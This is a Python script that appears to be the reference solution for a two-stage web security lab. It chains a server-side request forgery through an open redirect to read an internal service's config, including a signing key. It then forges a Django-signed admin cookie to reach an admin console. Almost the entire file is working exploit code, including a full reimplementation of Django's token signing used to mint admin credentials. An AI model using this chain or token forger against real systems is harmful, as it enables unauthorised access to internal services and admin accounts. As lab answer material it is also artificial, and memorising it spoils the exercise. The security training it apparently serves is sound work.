#!/usr/bin/env python3
"""Reference exploit for lab 24 (Internal tools), a two-stage chain.

Usage: python solve.py http://127.0.0.1:<port>

Stage 1 (SSRF via open redirect): the status checker only fetches pages on intranet.corp, but
it follows redirects and the dashboard has an open redirect at /continue/?next=. We point the
checker at the dashboard's own open redirect, which bounces to the internal provisioning
service; the fetch follows it and returns the service's /config. That response holds stage1's
flag (deploy_token) and the admin token signing key.

Stage 2 (forge an admin token): with that signing key we forge a django.core.signing token
with role "admin", set it as the admin cookie and read stage2's flag from the admin console.

Standard library only. Reproduces django.core.signing.dumps() with the defaults (JSON
serializer, TimestampSigner, HMAC-SHA256, default salt "django.core.signing", base62 timestamp).
Prints {"stage1": "FLAG{...}", "stage2": "FLAG{...}"} and exits 0 on success.
"""
import base64
import hashlib
import hmac
import json
import re
import sys
import time
import urllib.parse
import urllib.request

REDIRECT_HOST = "http://intranet.corp:8000"          # the allow-listed host (the app itself)
INTERNAL_TARGET = "http://provisioning.internal:9000/config"
ADMIN_COOKIE = "internal-tools_admin"
DEFAULT_SALT = "django.core.signing"                 # django.core.signing default salt

BASE62 = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"


def b62(n):
    if n == 0:
        return "0"
    sign, n, out = ("-" if n < 0 else ""), abs(n), ""
    while n:
        out = BASE62[n % 62] + out
        n //= 62
    return sign + out


def b64(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def salted_hmac(key_salt, value, secret):
    key = hashlib.sha256((key_salt + secret).encode()).digest()
    return hmac.new(key, value.encode(), hashlib.sha256).digest()


def django_dumps(obj, secret, salt=DEFAULT_SALT):
    data = json.dumps(obj, separators=(",", ":")).encode()
    value = f"{b64(data)}:{b62(int(time.time()))}"
    return f"{value}:{b64(salted_hmac(salt + 'signer', value, secret))}"


def stage1(base):
    """Returns (flag, signing_key) read through the SSRF chain."""
    inner = f"{REDIRECT_HOST}/continue/?" + urllib.parse.urlencode({"next": INTERNAL_TARGET})
    url = f"{base}/?" + urllib.parse.urlencode({"url": inner})
    page = urllib.request.urlopen(url, timeout=20).read().decode()

    flag = re.search(r"FLAG\{[0-9a-f]+\}", page)
    key = re.search(r"[0-9a-f]{64}", page)
    if not flag or not key:
        sys.exit("stage1: the SSRF response did not contain the flag and key")
    return flag.group(0), key.group(0)


def stage2(base, signing_key):
    token = django_dumps({"username": "admin", "role": "admin"}, signing_key)
    request = urllib.request.Request(f"{base}/console/")
    request.add_header("Cookie", f"{ADMIN_COOKIE}={token}")
    page = urllib.request.urlopen(request, timeout=10).read().decode()
    flag = re.search(r"FLAG\{[0-9a-f]+\}", page)
    if not flag:
        sys.exit("stage2: the forged admin token was rejected, no flag on the console")
    return flag.group(0)


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    flag1, signing_key = stage1(base)
    flag2 = stage2(base, signing_key)
    print(json.dumps({"stage1": flag1, "stage2": flag2}))


if __name__ == "__main__":
    main()
